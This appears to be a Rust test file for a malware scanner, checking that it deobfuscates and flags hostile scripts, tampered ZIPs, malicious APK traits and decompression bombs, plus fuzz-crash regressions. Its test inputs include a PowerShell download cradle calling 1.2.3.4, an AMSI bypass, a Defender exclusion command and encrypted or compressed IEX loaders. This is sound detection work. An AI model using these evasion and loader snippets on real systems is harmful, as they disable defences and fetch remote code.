    let ps_var = format!("$p = \"{b64_long}\"; [IO.Compression.GzipStream]::new([IO.MemoryStream][Convert]::FromBase64String($p), 0)");
    let blobs = crate::containers::extract_deobfuscated_blobs(ps_var.as_bytes(), 1 << 20, 4 << 20);
    assert!(blobs.iter().any(|b| b == &long_secret), "expected gunzipped PS1 payload from variable-stored base64");

    // 2. PowerShell backtick deobfuscation
    let ps_bt = b"I`n`v`o`k`e-E`x`p`r`e`s`s`i`o`n (N`e`w-O`b`j`e`c`t Net.WebClient).DownloadString('http://1.2.3.4/a')";
    let blobs = crate::containers::extract_deobfuscated_blobs(ps_bt, 1 << 20, 4 << 20);
    assert!(blobs.iter().any(|b| b.windows(17).any(|w| w == b"Invoke-Expression")), "expected backtick-stripped PS1");

    // 3. JS/VBS literal string concatenation folding (>= 8 joins)
    let js_cat = br#"var o = new ActiveXObject("W"+"S"+"c"+"r"+"i"+"p"+"t"+"."+"S"+"h"+"e"+"l"+"l"); o.Run("cmd.exe");"#;
    let blobs = crate::containers::extract_deobfuscated_blobs(js_cat, 1 << 20, 4 << 20);
    assert!(blobs.iter().any(|b| b.windows(13).any(|w| w == b"WScript.Shell")), "expected folded string concats");

    // 4. String.fromCharCode with simple arithmetic
    let js_cc = b"eval(String.fromCharCode(87,83,99,114,105,112,116,46,83,104,101,108,108,46,82,117,110));";
    let blobs = crate::containers::extract_deobfuscated_blobs(js_cc, 1 << 20, 4 << 20);
    assert!(blobs.iter().any(|b| b.starts_with(b"WScript.Shell.Run")), "expected decoded fromCharCode");

    // 5. VBScript Chr(a+b) runs (>= 16 calls)
    let vbs_chr = b"s = Chr(80+7)&Chr(83)&Chr(99)&Chr(114)&Chr(105)&Chr(112)&Chr(116)&Chr(46)&Chr(83)&Chr(104)&Chr(101)&Chr(108)&Chr(108)&Chr(46)&Chr(82)&Chr(117)&Chr(110)";
    let blobs = crate::containers::extract_deobfuscated_blobs(vbs_chr, 1 << 20, 4 << 20);
    assert!(blobs.iter().any(|b| b == b"WScript.Shell.Run"), "expected decoded VBScript Chr() run");

    // 6. JS \xHH / \u00HH hex escapes (>= 16 escapes)
    let js_hex = br#"var s = "\x57\x53\x63\x72\x69\x70\x74\x2e\x53\x68\x65\x6c\x6c\x2e\x52\x75\x6e";"#;
    let blobs = crate::containers::extract_deobfuscated_blobs(js_hex, 1 << 20, 4 << 20);
    assert!(blobs.iter().any(|b| b.windows(17).any(|w| w == b"WScript.Shell.Run")), "expected unescaped JS hex literals");
}

fn encode_b64_test(data: &[u8]) -> String {
    const T: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::with_capacity(data.len().div_ceil(3) * 4);
    for c in data.chunks(3) {
        let b0 = c[0] as u32;
        let b1 = c.get(1).copied().unwrap_or(0) as u32;
        let b2 = c.get(2).copied().unwrap_or(0) as u32;
        let n = (b0 << 16) | (b1 << 8) | b2;
        out.push(T[((n >> 18) & 63) as usize] as char);
        out.push(T[((n >> 12) & 63) as usize] as char);
        out.push(if c.len() > 1 { T[((n >> 6) & 63) as usize] as char } else { '=' });
        out.push(if c.len() > 2 { T[(n & 63) as usize] as char } else { '=' });
    }
    out
}

#[test]
fn test_obfuscated_ps1_and_wsh_heuristics() {
    let eval = |data: &[u8]| {
        let mut c = crate::heur::Collector::new(crate::url::extract::Policy::Alert);
        c.visit(data, crate::filetype::Kind::Text, 0, 0);
        c.finish()
    };

    // Positive: PowerShell reflective .NET load
    let r = eval(b"$asm = [System.Reflection.Assembly]::Load($bytes); $asm.EntryPoint.Invoke($null, $null)");
    assert!(r.suspicious(), "expected PsReflectiveLoad, got {}", r.score);

    // Positive: PowerShell AMSI bypass + Defender exclusion
    let r = eval(b"[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)");
    assert!(r.suspicious(), "expected PsAmsiBypass, got {}", r.score);
    let r = eval(b"Add-MpPreference -ExclusionPath C:\\Users\\Public\\AppData");
    assert!(r.suspicious(), "expected PsAmsiBypass (MpPreference), got {}", r.score);

    // Positive: PowerShell compressed loader
    let r = eval(b"$ms = New-Object IO.MemoryStream(,[Convert]::FromBase64String($s)); $gz = New-Object IO.Compression.GzipStream($ms, 0); IEX (New-Object IO.StreamReader($gz)).ReadToEnd()");
    assert!(r.suspicious(), "expected PsCompressedLoader, got {}", r.score);

    // Positive: PowerShell -bxor cradle
    let r = eval(b"$d = $b | % { $_ -bxor 0x42 }; IEX ([Text.Encoding]::UTF8.GetString($d))");
    assert!(r.suspicious(), "expected PsObfuscatedCradle, got {}", r.score);

    // Positive: Obfuscated WSH (VBScript Split+Replace)
    let r = eval(b"Set x = WScript.CreateObject(Replace(Split(\"W|S|c|r|i|p|t\", \"|\")(0), \"a\", \"\")) : WScript.Sleep 1000");
    assert!(r.suspicious(), "expected WshObfuscatedExec, got {}", r.score);

    // Positive: VBScript ExecuteGlobal obfuscated
    let r = eval(b"Dim z : z = StrReverse(\"nur.llehS\") : ExecuteGlobal z");
    assert!(r.suspicious(), "expected VbsExecuteObf, got {}", r.score);

    // Positive: Obfuscated JScript ActiveXObject
    let r = eval(br#"var f = new Function("a", "return String.fromCharCode(a)"); var o = new ActiveXObject(f(87));"#);
    assert!(r.suspicious(), "expected JsObfuscatedActiveX, got {}", r.score);

    // Negative: Clean browser JS bundle with legacy IE ActiveXObject + DOM + fromCharCode
    let clean_web_js = b"function xhr(){ if(window.XMLHttpRequest) return new XMLHttpRequest(); return new ActiveXObject('Microsoft.XMLHTTP'); } document.addEventListener('click', function(){ var nodes = document.querySelectorAll('a'); return String.fromCharCode(65) + 'x'.charCodeAt(0); });";
    let r = eval(clean_web_js);
    assert!(!r.suspicious(), "clean browser JS must not trigger suspicious, got score {} ({:?})", r.score, r.hits);

    // Negative: Clean PowerShell download script without obfuscation
    let clean_ps = b"Invoke-WebRequest -Uri https://example.com/release.tar.gz -OutFile release.tar.gz\n";
    let r = eval(clean_ps);
    assert!(!r.suspicious(), "clean PS download must not trigger suspicious, got score {}", r.score);

    // Negative: Clean Python SQL cursor.execute with split/replace
    let clean_py = b"def run(cur, s):\n    q = s.split(',')[0].replace('a', 'b')\n    cur.execute(q)\n";
    let r = eval(clean_py);
    assert!(!r.suspicious(), "clean Python SQL execute must not trigger suspicious, got score {}", r.score);
}

#[cfg(feature = "endpoint")]
#[test]
fn test_update_yara_forge_extended_and_sim_local() {
    // 1. yara-forge-extended is registered as opt-in and documented in --list-feeds
    let ext = crate::update::FEEDS.iter().find(|f| f.id == "yara-forge-extended").expect("yara-forge-extended feed");
    assert!(!ext.default_enabled);
    let txt = crate::update::list_feeds_text();
    assert!(txt.contains("yara-forge-extended"));
    assert!(txt.contains("--sim-db"));

    // 2. Offline --sim-db update with local --sim-input works with no API key
    let dir = std::env::temp_dir().join(format!("scour_sim_update_test_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let imp_file = dir.join("local.imp");
    std::fs::write(&imp_file, "0123456789abcdef0123456789abcdef TestFamily.Imphash\n").unwrap();
    let out_sim = dir.join("out.scsim");
    let feeds_dir = dir.join("feeds");

    let mk_opts = |force: bool| crate::update::UpdateOptions {
        feeds: Vec::new(),
        feeds_dir: feeds_dir.clone(),
        out_db: None,
        ml_out: None,
        clamav_dir: None,
        clamav_mirror: None,
        run_freshclam: false,
        extra_inputs: Vec::new(),
        include_pua: false,
        include_indicators: false,
        ignore_sigs: Vec::new(),
        delta: false,
        abusech_key: None,
        reload_url: None,
        api_key: None,
        url: None,
        sim: Some(crate::update::SimUpdateOptions {
            out_db: out_sim.clone(),
            inputs: vec![format!("local:imphash:{}", imp_file.display())],
            exclude_files: Vec::new(),
            default_exclude: true,
            min_interval: crate::update::SIM_DEFAULT_INTERVAL,
            force,
        }),
    };

    let rep1 = crate::update::run_update(&mk_opts(false)).unwrap();
    let s1 = rep1.sim.expect("sim report");
    assert!(s1.compiled);
    assert_eq!(s1.imp, 1);
    assert!(out_sim.is_file());

    // Second run with unchanged inputs skips recompile
    let rep2 = crate::update::run_update(&mk_opts(false)).unwrap();
    let s2 = rep2.sim.expect("sim report 2");
    assert!(!s2.compiled);

    // Forced run recompiles
    let rep3 = crate::update::run_update(&mk_opts(true)).unwrap();
    let s3 = rep3.sim.expect("sim report 3");
    assert!(s3.compiled);
    assert_eq!(s3.imp, 1);

    // 3. Keyless mode without --sim-input returns a clear actionable error (when env var unset)
    let keyless_opts = crate::update::UpdateOptions {
        feeds: Vec::new(),
        feeds_dir: dir.join("feeds_keyless"),
        out_db: None,
        ml_out: None,
        clamav_dir: None,
        clamav_mirror: None,
        run_freshclam: false,
        extra_inputs: Vec::new(),
        include_pua: false,
        include_indicators: false,
        ignore_sigs: Vec::new(),
        delta: false,
        abusech_key: Some("".into()),
        reload_url: None,
        api_key: None,
        url: None,
        sim: Some(crate::update::SimUpdateOptions {
            out_db: dir.join("keyless.scsim"),
            inputs: Vec::new(),
            exclude_files: Vec::new(),
            default_exclude: true,
            min_interval: crate::update::SIM_DEFAULT_INTERVAL,
            force: false,
        }),
    };
    if std::env::var("ABUSECH_AUTH_KEY").unwrap_or_default().trim().is_empty() {
        let err = crate::update::run_update(&keyless_opts).unwrap_err();
        let msg = format!("{err:#}");
        assert!(msg.contains("ABUSECH_AUTH_KEY") && msg.contains("--sim-input"), "unexpected keyless error: {msg}");
    }

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn test_fuzz_regression_malformed_jpeg_sampling_factors() {
    // Reproducer from 8-hour overnight fuzz run (551-byte SOF2 progressive JPEG with
    // components 1=1x1, 2=1x1, 3=2x2): previously panicked inside zune-jpeg 0.5.15
    // `upsample_hv_avx2` (`input.len() * 2 <= scratch_space.len()`).
    let b64 = b"/9j/4AAQSkZJRgABAQAAAQABAAD/2wBDAAMCAgMCAgMDAwMEAwMEBQgFBQQEBQoHBwYIDAoMDAsKCwsNDhIQDQ4RDgsLEBYQERMUFRUVDA8XGBYUGBIUFRT/2wBDAQMEBAEEBQkFBQkUDQsNFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBT/wgARCAACAAIDAREAAhEBAyIB/8QAFAABAAAAAAAAAAAAAAAAAAAAB//EABUBAQEAAAAAAAAAAAAAAAAAAAED/9oADAMBAAIQAxAAAAFoqf/EABcQAAMBAAAAAAAAAAAAAAAAAAECAxP/2gAIAQEAAQUCs51//8QAFBEBAAAAAAAAAAAAAAAAAAAAAP/aAAgBAwEBPwF//8QAFREBAQAAAAAAAAAAAAAAAAAAAQD/2gAIAQIBAT8BC//EABgQAAIDAAAAAAAAAAAAAAAAAAABAiEx/9oACAEBAAY/Ap29Z//EABcQAQADAAAAAAAAAAAAAAAAAAEAUWH/2gAIAQEAAT8hCYRds//aAAwDAQACAAMAAAAQP//EABYRAAMAAAAAAAAAAAAAAAAAAAABEf/aAAgBAwEBPxCs/8QAFxEAAwEAAAAAAAAAAAAAAAAAAAERMf/aAAgBAgEBPxBEw//EABcQAQADAAAAAAAAAAAAAAAAAAEAESH/2gAIAQEAAT8QLiCAdGp//9k=";
    let jpg = crate::mime::decode_base64(b64, 4096);
    assert_eq!(jpg.len(), 551);
    assert_eq!(crate::img::fuzzy_image_hash(&jpg), None);
    crate::fuzzing::fuzz_all_parsers(&jpg);
}

#[test]
fn test_zip_evasion_orphan_lfh_and_name_mismatch() {
    use std::io::Write;

    let dir = std::env::temp_dir().join(format!("scour_zip_evasion_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let payload = b"ZIP_EVASION_SECRET_PAYLOAD_99999";
    std::fs::write(dir.join("sig.ndb"), format!("Test.ZipEvasion:0:*:{}\n", crate::cvd::hex(payload))).unwrap();
    let db_path = dir.join("evasion.scdb");
    crate::compile::compile(std::slice::from_ref(&dir), &db_path).unwrap();
    let db = crate::db::Db::open(&db_path).unwrap();
    let lim = Limits { file_heuristics: crate::url::extract::Policy::Alert, ..Limits::default() };

    // Build a minimal valid stored ZIP containing `readme.txt`
    let mut base_zip = Vec::new();
    {
        let mut zw = zip::ZipWriter::new(std::io::Cursor::new(&mut base_zip));
        let opts = zip::write::SimpleFileOptions::default().compression_method(zip::CompressionMethod::Stored);
        zw.start_file("readme.txt", opts).unwrap();
        zw.write_all(b"harmless text").unwrap();
        zw.finish().unwrap();
    }

    // Helper: craft a raw stored Local File Header (`PK\x03\x04`)
    let make_lfh = |name: &[u8], body: &[u8]| -> Vec<u8> {
        let mut v = Vec::new();
        v.extend_from_slice(b"PK\x03\x04");
        v.extend_from_slice(&20u16.to_le_bytes()); // version
        v.extend_from_slice(&0u16.to_le_bytes());  // flags
        v.extend_from_slice(&0u16.to_le_bytes());  // method = stored
        v.extend_from_slice(&0u32.to_le_bytes());  // mod time/date
        v.extend_from_slice(&0u32.to_le_bytes());  // crc32
        v.extend_from_slice(&(body.len() as u32).to_le_bytes()); // comp_size
        v.extend_from_slice(&(body.len() as u32).to_le_bytes()); // uncomp_size
        v.extend_from_slice(&(name.len() as u16).to_le_bytes());
        v.extend_from_slice(&0u16.to_le_bytes());  // extra len
        v.extend_from_slice(name);
        v.extend_from_slice(body);
        v
    };

    // 1. Orphaned LFH appended BEFORE the Central Directory? Even simpler: corrupt-EOCD ZIP
    // (valid LFH with payload, EOCD truncated so zip::ZipArchive fails) -> LFH fallback must still detect!
    let corrupt_eocd = make_lfh(b"hidden.bin", payload);
    assert_eq!(
        Scanner::new(&db, &lim).scan(&corrupt_eocd),
        Some("Test.ZipEvasion".into()),
        "corrupt-EOCD ZIP must still be scanned via LFH fallback"
    );

    // 2. Valid ZIP + orphaned unreferenced LFH appended after EOCD (hidden from CD!)
    let mut orphan_zip = base_zip.clone();
    orphan_zip.extend_from_slice(&make_lfh(b"orphan.bin", payload));
    assert_eq!(
        Scanner::new(&db, &lim).scan(&orphan_zip),
        Some("Test.ZipEvasion".into()),
        "unreferenced orphan LFH in valid ZIP must be scanned"
    );

    // 3. Central Directory vs Local File Header filename mismatch (`invoice.pdf` in CD vs `invoice.exe` in LFH)
    let mut mismatch_zip = Vec::new();
    {
        let mut zw = zip::ZipWriter::new(std::io::Cursor::new(&mut mismatch_zip));
        let opts = zip::write::SimpleFileOptions::default().compression_method(zip::CompressionMethod::Stored);
        zw.start_file("invoice.pdf", opts).unwrap();
        zw.write_all(b"benign bytes").unwrap();
        zw.finish().unwrap();
    }
    // Tamper ONLY the Local File Header's filename from `invoice.pdf` -> `invoice.exe` (same length = 11!)
    assert_eq!(&mismatch_zip[30..41], b"invoice.pdf");
    mismatch_zip[30..41].copy_from_slice(b"invoice.exe");
    let rep = Scanner::new(&db, &lim).scan_report(&mismatch_zip, true);
    let h = rep.heuristics.expect("heuristics report");
    assert!(
        h.suspicious() && h.hits.iter().any(|x| x.sig == crate::heur::Sig::ZipTamperedHeaders),
        "expected ZipTamperedHeaders on CD/LFH mismatch, got score {} ({:?})",
        h.score,
        h.hits
    );

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn test_apk_dex_padded_script_and_dos_limits() {
    use flate2::{write::GzEncoder, Compression};
    use std::io::Write;

    let dir = std::env::temp_dir().join(format!("scour_hardened_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join("empty.ndb"), "").unwrap();
    let db_path = dir.join("empty.scdb");
    crate::compile::compile(std::slice::from_ref(&dir), &db_path).unwrap();
    let db = crate::db::Db::open(&db_path).unwrap();

    // 1. Synthetic Android APK with binary UTF-16LE AndroidManifest.xml + classes.dex
    let mut apk = Vec::new();
    {
        let mut zw = zip::ZipWriter::new(std::io::Cursor::new(&mut apk));
        let opts = zip::write::SimpleFileOptions::default().compression_method(zip::CompressionMethod::Stored);
        let mut axml = vec![0x03, 0x00, 0x08, 0x00, 0, 0, 0, 0];
        for s in ["android.permission.BIND_ACCESSIBILITY_SERVICE", "android.permission.READ_SMS", "android.permission.RECEIVE_BOOT_COMPLETED"] {
            for b in s.as_bytes() {
                axml.push(*b);
                axml.push(0);
            }
            axml.extend_from_slice(&[0, 0]);
        }
        zw.start_file("AndroidManifest.xml", opts).unwrap();
        zw.write_all(&axml).unwrap();
        let mut dex = vec![0u8; 128];
        dex[..8].copy_from_slice(b"dex\n035\0");
        dex.extend_from_slice(b"Ldalvik/system/InMemoryDexClassLoader;\0Ljavax/crypto/Cipher;\0Ljava/net/HttpURLConnection;\0");
        zw.start_file("classes.dex", opts).unwrap();
        zw.write_all(&dex).unwrap();
        zw.finish().unwrap();
    }
    let lim_heur = Limits { file_heuristics: crate::url::extract::Policy::Alert, ..Limits::default() };
    let rep = Scanner::new(&db, &lim_heur).scan_report(&apk, true);
    let h = rep.heuristics.expect("apk heuristics");
    assert!(h.suspicious(), "expected APK suspicious, got score {}", h.score);
    assert!(h.hits.iter().any(|x| x.sig == crate::heur::Sig::ApkDynamicLoader));
    assert!(h.hits.iter().any(|x| x.sig == crate::heur::Sig::ApkSpywareRat));

    // 2. 2.5 MiB comment-padded JS dropper (payload only in tail past 2 MiB!)
    let mut padded_js = vec![b' '; (2 << 20) + (512 << 10)];
    for chunk in padded_js.chunks_mut(64) {
        chunk[0] = b'/';
        chunk[1] = b'/';
        chunk[63] = b'\n';
    }
    padded_js.extend_from_slice(b"\nvar w = WScript.CreateObject('WSc'+'ript.Sh'+'ell'); var s = 'a,b'.split(',').join(''); var c = s.charCodeAt(0);\n");
    let rep = Scanner::new(&db, &lim_heur).scan_report(&padded_js, true);
    assert!(rep.heuristics.as_ref().is_some_and(|h| h.suspicious()), "expected 2.5 MiB tail-padded JS dropper to be detected");

    // 3. PowerShell AES + FromBase64String encrypted loader
    let ps_aes = b"$a = New-Object Security.Cryptography.AesManaged; $d = $a.CreateDecryptor(); $b = [Convert]::FromBase64String($x); IEX ([Text.Encoding]::UTF8.GetString($d.TransformFinalBlock($b,0,$b.Length)))";
    let rep = Scanner::new(&db, &lim_heur).scan_report(ps_aes, true);
    assert!(rep.heuristics.as_ref().is_some_and(|h| h.suspicious()), "expected PS AES loader to be detected");

    // 4. Decompression bomb exceeding max_file_size triggers MaxFileSize cleanly & fast
    let mut gz_bomb = GzEncoder::new(Vec::new(), Compression::best());
    let zeros = vec![0u8; 64 << 10];
    for _ in 0..32 {
        gz_bomb.write_all(&zeros).unwrap(); // 2 MiB uncompressed -> ~2 KiB gzip!
    }
    let gz_bytes = gz_bomb.finish().unwrap();
    assert!(gz_bytes.len() < 8192);
    let lim_bomb = Limits { max_file_size: 256 << 10, alert_exceeds_max: true, ..Limits::default() };
    assert_eq!(
        Scanner::new(&db, &lim_bomb).scan(&gz_bytes),
        Some("Heuristics.Limits.Exceeded.MaxFileSize".into())
    );

    // 5. Clean-corpus FP regressions (from 207k /usr audit):
    //    - binary blob with accidental `iex` + backticks must NOT hit ps-obfuscated-cradle
    //    - release notes mentioning exec(), zlib.decompress(), b64decode() far apart must NOT hit py-obfuscated-exec
    //    - bash TCP client using `exec 3<>/dev/tcp/...` without shell redirect must NOT hit unix-reverse-shell
    let mut bin_blob = [0x01u8, 0x02, 0x03, 0x04, 0x80, 0x90, 0xff, 0x10].repeat(512);
    bin_blob.extend_from_slice(b" iex a`b c`d e`f g`h i`j k`l m`n ");
    let rep = Scanner::new(&db, &lim_heur).scan_report(&bin_blob, true);
    assert!(!rep.heuristics.as_ref().is_some_and(|h| h.suspicious()), "binary blob must not trigger script heuristics");

    let mut changelog = Vec::new();
    changelog.extend_from_slice(b"What's New in Python 3.14\n- Fixed exec() scoping in gh-12345.\n");
    changelog.resize(20_000, b' ');
    changelog.extend_from_slice(b"\n- Fixed zlib.decompress() buffer sizing.\n");
    changelog.resize(40_000, b' ');
    changelog.extend_from_slice(b"\n- Improved base64.b64decode() speed.\n");
    let rep = Scanner::new(&db, &lim_heur).scan_report(&changelog, true);
    assert!(!rep.heuristics.as_ref().is_some_and(|h| h.suspicious()), "Python release notes must not trigger py-obfuscated-exec");

    let wg_client = b"#!/bin/bash\nexec 3<>/dev/tcp/demo.wireguard.com/42912\nwg pubkey <<<\"$k\" >&3\nIFS=: read -r st pk port ip <&3\n";
    let rep = Scanner::new(&db, &lim_heur).scan_report(wg_client, true);
    assert!(!rep.heuristics.as_ref().is_some_and(|h| h.suspicious()), "plain /dev/tcp client must not trigger unix-reverse-shell");

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn test_fuzz_v040_regressions_png_plte_and_trailing_gzip() {
    // 1. 191-byte PNG from 5-hour ASan libFuzzer run (`fuzz_img`) with 52-byte PLTE chunk
    //    (52 % 3 == 1): previously panicked in upstream `png 0.18.1` `palette.rs:74`.
    let b64 = b"iVBORw0KGgoAAAANSUhEUgAAAAoAAAAgCAMAAAAc2xnfAAAANFBMVEX////I3fRlod9MktpSldtKkNlSlNvJ3vRkoN+qy+37/P6oyu1mod/6/P6oye3K3vQlZqLfKlCX4AAAAEZJREFUeAHlz7cVgDAQBNEz7Mmb/qtlHxGqQRP9dORIzd300wMWicwotTZ00lFFBpwEhAGX8Jw3tFonOqkBFktY6u6b+vUCDboDLPCIBe0AAAAASUVORK5CYII=";
    let png = crate::mime::decode_base64(b64, 4096);
    assert_eq!(png.len(), 191);
    assert_eq!(crate::img::fuzzy_image_hash(&png), None);
    crate::fuzzing::fuzz_all_parsers(&png);

    // 2. Corrupt GZIP ending with trailing 3-byte `\x1f\x8b\x08` magic (found in Stage 3B
    //    builtin `--profile fuzz` run at 3.4M iters): previously panicked OOB at `data[off + 3]`.
    let mut bad_gz = vec![0x1f, 0x8b, 0x08, 0x00, 0, 0, 0, 0, 0, 0, 0xff, 0xff, 0xff, 0xff, 0, 0, 0, 0, 0, 0, 0, 0];
    bad_gz.extend_from_slice(b"\x1f\x8b\x08");
    let dir = std::env::temp_dir().join(format!("scour_gz_oob_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join("e.ndb"), "").unwrap();
    let db_path = dir.join("e.scdb");
    crate::compile::compile(std::slice::from_ref(&dir), &db_path).unwrap();
    let db = crate::db::Db::open(&db_path).unwrap();
    let _ = Scanner::new(&db, &Limits::default()).scan(&bad_gz);

    // 3. 142-byte TIFF from 8-hour overnight ASan libFuzzer run (`fuzz_parsers`) with
    //    ImageLength=0xfa000001 and PlanarConfiguration=2: previously overflowed u32 in
    //    upstream `tiff 0.11.3` `decoder/image.rs:336` before `MAX_IMG_DIM` could be checked.
    let tiff_b64 = b"SUkqAAgAAAAKAAABBAABAAAAAQAAAAEBBAABAAAAAQAA+gIBAwABAAAACAAAAAMBAwABAAAABwAAAAYBAwABAAAABgAAABEBBAABAAAAhgAAABUBAwABAAAAAwAAABYBBAABAAAAAQAAABcBBAABAAAACAAAABwBAwABAAAAAgAAAAAAAAAdo4Scp6H8Mw==";
    let tiff = crate::mime::decode_base64(tiff_b64, 512);
    assert_eq!(tiff.len(), 142);
    assert_eq!(crate::img::fuzzy_image_hash(&tiff), None);
    crate::fuzzing::fuzz_all_parsers(&tiff);

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn test_deterministic_eof_truncation_and_magic_suffix_sweep() {
    use flate2::{write::GzEncoder, Compression};
    use std::io::Write;

    let dir = std::env::temp_dir().join(format!("scour_eof_sweep_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    // Audit regression: non-ASCII UTF-8 strings with byte length 32 / 124 in .hdb / .idb must not panic
    let utf8_32 = format!("a{}00000000000000000000000000000", "\u{00e9}"); // 1 + 2 + 29 = 32 bytes, non-ASCII at byte 1..3
    assert_eq!(utf8_32.len(), 32);
    std::fs::write(dir.join("bad.hdb"), format!("{utf8_32}:10:Bad.Utf8Hash\n")).unwrap();
    let utf8_124 = format!("a{}{}", "\u{00e9}", "0".repeat(121));
    assert_eq!(utf8_124.len(), 124);
    std::fs::write(dir.join("bad.idb"), format!("Icon:g1:g2:{utf8_124}\n")).unwrap();
    let db_path = dir.join("empty.scdb");
    crate::compile::compile(std::slice::from_ref(&dir), &db_path).unwrap();
    let db = crate::db::Db::open(&db_path).unwrap();
    let lim = Limits {
        max_file_size: 256 << 10,
        max_scan_size: 512 << 10,
        max_recursion: 6,
        max_files: 32,
        file_heuristics: crate::url::extract::Policy::Alert,
        ..Limits::default()
    };

    // Build compact valid seeds across core formats so every byte prefix 0..=len is tested.
    let mut gz = GzEncoder::new(Vec::new(), Compression::default());
    gz.write_all(b"hello gzip world\n").unwrap();
    let gz_seed = gz.finish().unwrap();

    let mut zip_seed = Vec::new();
    {
        let mut zw = zip::ZipWriter::new(std::io::Cursor::new(&mut zip_seed));
        zw.start_file("a.txt", zip::write::SimpleFileOptions::default().compression_method(zip::CompressionMethod::Deflated)).unwrap();
        zw.write_all(b"hello zip member").unwrap();
        zw.finish().unwrap();
    }

    let mut tar_seed = vec![0u8; 512];
    tar_seed[..5].copy_from_slice(b"a.txt");
    tar_seed[124..135].copy_from_slice(b"00000000005");
    tar_seed[156] = b'0';
    tar_seed[257..262].copy_from_slice(b"ustar");
    tar_seed.extend_from_slice(b"hello");
    tar_seed.resize(1024, 0);

    let ar_seed = b"!<arch>\na.txt/          0           0     0     100644  5         `\nhello\n".to_vec();
    let lz4_seed = vec![0x04, 0x22, 0x4d, 0x18, 0x60, 0x40, 0x82, 0x05, 0x00, 0x00, 0x80, b'h', b'e', b'l', b'l', b'o', 0, 0, 0, 0];
    let pdf_seed = b"%PDF-1.4\n1 0 obj\n<< /Length 5 >>\nstream\nhello\nendstream\nendobj\n%%EOF\n".to_vec();
    let mime_seed = b"From: a@b.com\r\nContent-Type: multipart/mixed; boundary=X\r\n\r\n--X\r\nContent-Type: text/plain\r\n\r\nbegin 644 a.bin\n%:&5L;&\\`\n`\nend\n--X--\r\n".to_vec();
    let rtf_seed = b"{\\rtf1{\\object\\objemb{\\*\\objdata 0105000002000000070000004141414100}}}".to_vec();
    let screnc_seed = b"#@~^CAAAAA==r^+.\\r`J*I==^#~@".to_vec();
    let svg_seed = b"<svg onload=\"eval(atob('QUFBQQ=='))\"><script>new Blob([])</script></svg>".to_vec();
    let mut elf_seed = vec![0u8; 64];
    elf_seed[..6].copy_from_slice(b"\x7fELF\x02\x01");
    let png_seed = crate::mime::decode_base64(
        b"iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==",
        256,
    );

    let seeds: Vec<&[u8]> = vec![
        &gz_seed, &zip_seed, &tar_seed, &ar_seed, &lz4_seed, &pdf_seed,
        &mime_seed, &rtf_seed, &screnc_seed, &svg_seed, &elf_seed, &png_seed,
    ];

    // 1. Every-byte EOF truncation sweep (0..=seed.len()) on all seeds
    for seed in &seeds {
        let cap = seed.len().min(300);
        for cut in 0..=cap {
            let prefix = &seed[..cut];
            crate::fuzzing::fuzz_all_parsers(prefix);
            let _ = Scanner::new(&db, &lim).scan_report(prefix, true);
        }
        // Also test the last 32 byte cuts for larger seeds (e.g., tar_seed)
        if seed.len() > cap {
            for cut in seed.len().saturating_sub(32)..=seed.len() {
                let prefix = &seed[..cut];
                crate::fuzzing::fuzz_all_parsers(prefix);
                let _ = Scanner::new(&db, &lim).scan_report(prefix, true);
            }
        }
    }

    // 2. Magic-at-EOF suffix sweep (catches `memmem::find` + unchecked `data[off + k]` panics)
    let magics: &[&[u8]] = &[
        b"PK\x03\x04", b"PK\x01\x02", b"PK\x05\x06", b"PK\x07\x08",
        b"\x1f\x8b\x08", b"BZh91AY&SY", b"\xfd7zXZ\x00", b"7z\xBC\xAF\x27\x1C",
        b"Rar!\x1A\x07\x00", b"Rar!\x1A\x07\x01\x00", b"!<arch>\n", b"\xED\xAB\xEE\xDB",
        b"\x04\x22\x4D\x18", b"\x28\xB5\x2F\xFD", b"MSCF", b"ITSF", b"-lh5-",
        b"koly", b"xar!", b"UPX!", b"NullsoftInst", b"%PDF-", b"\x89PNG\r\n\x1a\n",
        b"\xFF\xD8\xFF", b"#@~^", b"begin 644 ",
    ];
    let prefixes: &[&[u8]] = &[
        b"",
        &gz_seed[..gz_seed.len().saturating_sub(4)], // corrupt gzip prefix
        &zip_seed[..zip_seed.len().saturating_sub(10)], // corrupt zip prefix
        b"\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00",
        b"MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff\x00\x00",
    ];
    for pref in prefixes {
        for m in magics {
            for take in [m.len().saturating_sub(1), m.len()] {
                if take == 0 { continue; }
                let mut buf = Vec::with_capacity(pref.len() + take + 2);
                buf.extend_from_slice(pref);
                buf.extend_from_slice(&m[..take]);
                crate::fuzzing::fuzz_all_parsers(&buf);
                let _ = Scanner::new(&db, &lim).scan_report(&buf, true);
                buf.push(0x00);
                let _ = Scanner::new(&db, &lim).scan_report(&buf, true);
            }
        }
    }

    // 3. Agent quarantine restore path overlap regression (`POST /agent/quarantine/restore`)
    let overlap = "/agent/quarantine/restore";
    assert!(overlap.strip_prefix("/agent/quarantine/").and_then(|s| s.strip_suffix("/restore")).is_none());
    assert_eq!(
        "/agent/quarantine/abc123/restore".strip_prefix("/agent/quarantine/").and_then(|s| s.strip_suffix("/restore")),
        Some("abc123")
    );

    let _ = std::fs::remove_dir_all(&dir);
}
